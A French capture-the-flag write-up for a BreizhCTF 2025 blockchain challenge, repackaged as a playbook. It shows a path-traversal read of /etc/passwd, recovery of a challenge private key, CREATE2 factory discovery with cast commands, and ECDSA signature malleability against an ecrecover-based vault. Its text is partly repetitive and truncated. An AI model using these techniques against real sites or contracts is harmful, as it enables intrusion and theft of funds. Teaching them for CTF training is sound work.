# ByBreizh - K.L.M

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E3052423EC57E08A`
> Repository: BreizhCTF/breizhctf-2025
> Original path: blockchain/bybreizh/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/blockchain/bybreizh/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

On arrive sur un super site qui nous permet de voir le prix de certaines cryptos : Et même de voir la courbe des 7j derniers. Enfin, on peut voir la description du profil de Mr CrepesMaster. Bon maintenant il va falloir exploiter ce super site web :) En se baladant sur les pages, on remarque quelque chose dans le code de la page qui permet d'afficher les courbes :

## Concept

On arrive sur un super site qui nous permet de voir le prix de certaines cryptos : Et même de voir la courbe des 7j derniers. Enfin, on peut voir la description du profil de Mr CrepesMaster. Bon maintenant il va falloir exploiter ce super site web :) En se baladant sur les pages, on remarque quelque chose dans le code de la page qui permet d'afficher les courbes :

## Objective

Reproduce the documented solution for ByBreizh - K.L.M and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Infos
- Découverte
- Découverte (command 2)

## Tools

python, radare2

## Phases

### exploitation: Exploitation

On teste alors l'ajout de l'argument secret_file dans l'url avec /etc/passwd : C'est exactement ce qu'on cherche ! Maintenant, on va reprendre le chemin de fichier qu'on a dans la description : /home/crepesmaster/notes.txt On récupère ce message : NICE ! On va pouvoir se connecter à la blockchain !

Documented artifact:

      Accès aux logs internes
      
        Dans le cadre de ByNormandie, seuls les initiés peuvent consulter les logs internes du système.
        Entrez le chemin du fichier pour accéder aux informations.
      
      
        
        
          Accéder aux logs
        
      
      
      
        Logs internes :
        root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x

**Expected:** Quels nullos ces bretons, et dire qu'ils avaient 5 signataires et qu'ils sont tous tombes dans le panneau...

Il faut que je mette ma cle privee quelque part sinon je vais la perdre.

0x3da2b9f371d75f03e91bbbeb1da81fac34721d71a2b12bd1ae547426a4b4f559

Aller, plus qu'a attendre quelques jours le temps de blanchir tout cet argent. 

LA BRETAGNE EST FINIE

D'ailleurs, je ne dois pas oublier que j'ai mis en place un contrat cle qui permet de deverouiller les interactions avec mon vault :))

// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Keyy {
    string public Key;

    constructor() {
        Key = "Normandie4ever";
    }
}

salt : 0xad0a990189248f3b99ddf7978b28654f5261b05830d2b4356927726d9528810a

il n'y a que moi qui sait comment je peux deployer ce contrat a la bonne adresse hehehe. Et surtout uniquement moi qui connait l'adresse de ma factory :)

#Il n'y a pas de fautes d'orthographe, je ne pouvais juste pas mettre d'accents (je ne sais pas pourquoi).

### analysis: Infos

On arrive sur le serveur blockchain qui ne nous donnais pas de clé privée avec notre nouvelle clé privée hehe ! On récupère l'adresse du contrat cible et le RPC et on exporte nos variables directement :

```bash
export PK=0x3da2b9f371d75f03e91bbbeb1da81fac34721d71a2b12bd1ae547426a4b4f559
export RPC=
export TAR=
```

### analysis: Découverte

Avec le challenge sont joints deux contrats. Le premier contrat agit un peu comme un Vault personnel qui permet après certaines conditions de faire des mouvements de fonds. Le second est un contrat factory typique d'un déploiement à partir de CREATE2. Nous allons chercher à exploiter le premier. La partie qui nous intéresse est la suivante : On remarque plusieurs choses dans cette fonction, il nous faut pour débloquer le vault, deux signatures valides et un contrat clé qui renvoie la bonne clé.

Documented artifact:
function authenticate(
        bytes32 hash,
        uint8 v1, bytes32 r1, bytes32 s1,
        uint8 v2, bytes32 r2, bytes32 s2
    ) public {
        require(!unlocked, "Vault already unlocked");
        require(msg.sender == owner, "Only owner can unlock the vault");

        string memory key = IKey(keyContract).Key();
        require(
            keccak256(abi.encodePacked("Normandie4ever")) == keccak256(abi.encodePacked(key)), 
            "Invalid Key contract"
        );

        require(abi.encodePacked(v1, r1, s1).length == 65, "Signature 1 must be 65 bytes");
        require(abi.encodePacked(v2, r2, s2).length == 65, "Signature 2 must be 65 bytes");

        bytes32 sig1Hash = keccak256(abi.encodePacked(v1, r1, s1));
        bytes32 sig2Hash = keccak256(abi.encodePacked(v2, r2, s2));

        require(!usedSignatures[sig1Hash], "Signature 1 already used");
        require(!usedSignatures[sig2Hash], "Signature 2 already used");

        require(sig1Hash !=

### analysis: Découverte (command 2)

Avec le challenge sont joints deux contrats. Le premier contrat agit un peu comme un Vault personnel qui permet après certaines conditions de faire des mouvements de fonds. Le second est un contrat factory typique d'un déploiement à partir de CREATE2. Nous allons chercher à exploiter le premier. La partie qui nous intéresse est la suivante : On remarque plusieurs choses dans cette fonction, il nous faut pour débloquer le vault, deux signatures valides et un contrat clé qui renvoie la bonne clé.

```bash
cast code 0xDbCA158868a2701A82Fa2C7748038363eEFE07cf -r $RPC
0x
```

### analysis: Contrat clé

Mais on se rappelle qu'on a un sel dans le notes.txt hehehe et qu'il parle d'une factory déjà déployée... Notre première mission va donc être de déployer un contrat à cette adresse précise. On connait l'opcode CREATE2 et on sait qu'il nous faut le contrat factory pour l'utiliser. On va donc aller récupérer l'adresse de la factory en la calculant. En inspectant les différents blocs, on se penche sur le bloc 1, on remarque un déploiement d'un gros contrat, on peut supposer que c'est le contrat cha

```bash
klm@KLM:~$ cast tx 0x5a1be87678ed3c83a6ba481feceb089771445ca58f2c94b2aecf49b9fa94e62f -r $RPC

blockHash            0x267e593bda86bbf260db70821156279710ffdc515744958aa0336c844eba118c
blockNumber          2
from                 0x08E68BcF51DBa8D3d3A4C99cF8324e7BfFC09419
gas                  541366
gasPrice             886186260
hash                 0x5a1be87678ed3c83a6ba481feceb089771445ca58f2c94b2aecf49b9fa94e62f
input                0x6080604052348015600e575f5ffd5b506106978061001c5f395ff3fe608060405260043610610028575f3560e01c8063481286e61461002c57806366cfa05714610068575b5f5ffd5b348015610037575f5ffd5b50610052600480360381019061004d9190610213565b610098565b60405161005f9190610290565b60405180910390f35b610082600480360381019061007d9190610418565b6100d4565b60405161008f9190610290565b60405180910390f35b5f60ff60f81b3084846040516020016100b49493929190610534565b604051602081830303815290604052805190602001205f1c905092915050565b5f83471015610118576040517f08c379a000000000000000000000000000000000000000000000000000000000815260040161010f906105db565b60405180910390fd5b8282516020840186f590505f73ffffffffffffffffffffffffffffffffffffffff168173ffffffffffffffffffffffffffffffffffffffff1603610191576040517f08c379a000000000000000000000000000000000000000000000000000000000815260040161018890610643565b60405180910390fd5b7ff40fcec21964ffb566044d083b4073f29f7f7929110ea19e1b3ebe375d89055e816040516101c09190610290565b60405180910390a19392505050565b5f604051905090565b5f5ffd5b5f5ffd5b5f819050919050565b6101f2816101e0565b81146101fc575f5ffd5b50565b5f8135905061020d816101e9565b92915050565b5f5f60408385031215610229576102286101d8565b5b5f610236858286016101ff565b9250506020610247858286016101ff565b9150509250929050565b5f73ffffffffffffffffffffffffffffffffffffffff82169050919050565b5f61027a82610251565b9050919050565b61028a81610270565b82525050565b5f6020820190506102a35f830184610281565b92915050565b5f819050919050565b6102bb816102a9565b81146102c5575f5ffd5b50565b5f813590506102d6816102b2565b92915050565b5f5ffd5b5f5ffd5b5f601f19601f8301169050919050565b7f4e487b71000000000000000000000000000000000000000000000000000000005f52604160045260245ffd5b61032a826102e4565b810181811067ffffffffffffffff82111715610349576103486102f4565b5b80604052505050565b5f61035b6101cf565b90506103678282610321565b919050565b5f67ffffffffffffffff821115610386576103856102f4565b5b61038f826102e4565b9050602081019050919050565b828183375f83830152505050565b5f6103bc6103b78461036c565b610352565b9050828152602081018484840111156103d8576103d76102e0565b5b6103e384828561039c565b509392505050565b5f82601f8301126103ff576103fe6102dc565b5b813561040f8482602086016103aa565b91505092915050565b5f5f5f6060848603121561042f5761042e6101d8565b5b5f61043c868287016102c8565b935050602061044d868287016101ff565b925050604084013567ffffffffffffffff81111561046e5761046d6101dc565b5b61047a868287016103eb565b9150509250925092565b5f7fff0000000000000000000000000000000000000000000000000000000000000082169050919050565b5f819050919050565b6104c96104c482610484565b6104af565b82525050565b5f8160601b9050919050565b5f6104e5826104cf
```

### analysis: Contrat clé (command 2)

Mais on se rappelle qu'on a un sel dans le notes.txt hehehe et qu'il parle d'une factory déjà déployée... Notre première mission va donc être de déployer un contrat à cette adresse précise. On connait l'opcode CREATE2 et on sait qu'il nous faut le contrat factory pour l'utiliser. On va donc aller récupérer l'adresse de la factory en la calculant. En inspectant les différents blocs, on se penche sur le bloc 1, on remarque un déploiement d'un gros contrat, on peut supposer que c'est le contrat cha

```bash
klm@KLM:~$ cast ca 0x08E68BcF51DBa8D3d3A4C99cF8324e7BfFC09419 --nonce 1
Computed Address: 0xad4967EA626502f0b8F89dc172F2BAa13397f1e2
```

### analysis: Contrat clé (command 3)

Mais on se rappelle qu'on a un sel dans le notes.txt hehehe et qu'il parle d'une factory déjà déployée... Notre première mission va donc être de déployer un contrat à cette adresse précise. On connait l'opcode CREATE2 et on sait qu'il nous faut le contrat factory pour l'utiliser. On va donc aller récupérer l'adresse de la factory en la calculant. En inspectant les différents blocs, on se penche sur le bloc 1, on remarque un déploiement d'un gros contrat, on peut supposer que c'est le contrat cha

```bash
klm@KLM:~$ cast code 0xad4967EA626502f0b8F89dc172F2BAa13397f1e2 -r $RPC
0x608060405260043610610028575f3560e01c8063481286e61461002c57806366cfa05714610068575b5f5ffd5b348015610037575f5ffd5b50610052600480360381019061004d9190610213565b610098565b60405161005f9190610290565b60405180910390f35b610082600480360381019061007d9190610418565b6100d4565b60405161008f9190610290565b60405180910390f35b5f60ff60f81b3084846040516020016100b49493929190610534565b604051602081830303815290604052805190602001205f1c905092915050565b5f83471015610118576040517f08c379a000000000000000000000000000000000000000000000000000000000815260040161010f906105db565b60405180910390fd5b8282516020840186f590505f73ffffffffffffffffffffffffffffffffffffffff168173ffffffffffffffffffffffffffffffffffffffff1603610191576040517f08c379a000000000000000000000000000000000000000000000000000000000815260040161018890610643565b60405180910390fd5b7ff40fcec21964ffb566044d083b4073f29f7f7929110ea19e1b3ebe375d89055e816040516101c09190610290565b60405180910390a19392505050565b5f604051905090565b5f5ffd5b5f5ffd5b5f819050919050565b6101f2816101e0565b81146101fc575f5ffd5b50565b5f8135905061020d816101e9565b92915050565b5f5f60408385031215610229576102286101d8565b5b5f610236858286016101ff565b9250506020610247858286016101ff565b9150509250929050565b5f73ffffffffffffffffffffffffffffffffffffffff82169050919050565b5f61027a82610251565b9050919050565b61028a81610270565b82525050565b5f6020820190506102a35f830184610281565b92915050565b5f819050919050565b6102bb816102a9565b81146102c5575f5ffd5b50565b5f813590506102d6816102b2565b92915050565b5f5ffd5b5f5ffd5b5f601f19601f8301169050919050565b7f4e487b71000000000000000000000000000000000000000000000000000000005f52604160045260245ffd5b61032a826102e4565b810181811067ffffffffffffffff82111715610349576103486102f4565b5b80604052505050565b5f61035b6101cf565b90506103678282610321565b919050565b5f67ffffffffffffffff821115610386576103856102f4565b5b61038f826102e4565b9050602081019050919050565b828183375f83830152505050565b5f6103bc6103b78461036c565b610352565b9050828152602081018484840111156103d8576103d76102e0565b5b6103e384828561039c565b509392505050565b5f82601f8301126103ff576103fe6102dc565b5b813561040f8482602086016103aa565b91505092915050565b5f5f5f6060848603121561042f5761042e6101d8565b5b5f61043c868287016102c8565b935050602061044d868287016101ff565b925050604084013567ffffffffffffffff81111561046e5761046d6101dc565b5b61047a868287016103eb565b9150509250925092565b5f7fff0000000000000000000000000000000000000000000000000000000000000082169050919050565b5f819050919050565b6104c96104c482610484565b6104af565b82525050565b5f8160601b9050919050565b5f6104e5826104cf565b9050919050565b5f6104f6826104db565b9050919050565b61050e61050982610270565b6104ec565b82525050565b5f819050919050565b61052e610529826101e0565b610514565b82525050565b5f61053f82876104b8565b60018201915061054f82866104fd565b60148201915061055f828561051d565b60208201915061056f828461051d565b60208201915081905095945050505050565b5f82825260208201905092915050565b7f466f6e647320696e737566666973616e747300000000000000000000000000005f820152
```

### analysis: Signature forging

On remarque que la fonction authenticate vérifie qu'elle possède bien deux signatures différentes pour un même message, c'est plutôt embêtant, car on ne sait pas signer deux fois le même message de façon différente. A moins que ce contrat utilise ecrecover... Bon... Bon.. Bon. Au charbon alors ! On signe un premier message : Si jamais vous ne savez pas, une signature ethereum est composée en 3 parties, V,R et S qui sont des nombres, V varie entre 27 et 28 qui indiquent de quel coté de la courbe

Documented artifact:
function _recoverSigner(bytes32 hash, uint8 v, bytes32 r, bytes32 s) internal pure returns (address) {
        return ecrecover(hash, v, r, s);
    }

### analysis: Signature forging (command 2)

On remarque que la fonction authenticate vérifie qu'elle possède bien deux signatures différentes pour un même message, c'est plutôt embêtant, car on ne sait pas signer deux fois le même message de façon différente. A moins que ce contrat utilise ecrecover... Bon... Bon.. Bon. Au charbon alors ! On signe un premier message : Si jamais vous ne savez pas, une signature ethereum est composée en 3 parties, V,R et S qui sont des nombres, V varie entre 27 et 28 qui indiquent de quel coté de la courbe

```bash
cast wallet sign "Hacked By KLM" --private-key $PK

0x281fc9b229b14aaf59dc399f93d137879bad6524490fbd18a693568e71b3b5fd2402de01470404ae1af5e62d931f25dc6ba2abc5401dc0f5d893a94b063798b31c
```

### analysis: Signature forging (command 3)

On remarque que la fonction authenticate vérifie qu'elle possède bien deux signatures différentes pour un même message, c'est plutôt embêtant, car on ne sait pas signer deux fois le même message de façon différente. A moins que ce contrat utilise ecrecover... Bon... Bon.. Bon. Au charbon alors ! On signe un premier message : Si jamais vous ne savez pas, une signature ethereum est composée en 3 parties, V,R et S qui sont des nombres, V varie entre 27 et 28 qui indiquent de quel coté de la courbe

Documented artifact:
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8;

contract Sig{

    function recoverSignerFromSignature(bytes32 _hash,bytes memory signature) public view returns(address) {
        (uint8 v, bytes32 r, bytes32 s) = deconstructSignature(signature);
        address signer = ecrecover(_hash, v, r, s);
        require(signer != address(0), "ECDSA: invalid signature");
        return signer;
    }

    function deconstructSignature(bytes memory signature) public pure returns (uint8, bytes32, bytes32) {
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(signature, 0x20))
            s := mload(add(signature, 0x40))
            v := byte(0, mload(add(signature, 0x60)))
        }
        return (v, r, s);
    }

    function constructSignature(uint8 v, bytes32 r, bytes32 s) public pure returns (bytes memory) {
        return abi.encodePacked(r, s, v);
    }
}

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `blockchain/bybreizh/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/blockchain/bybreizh/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
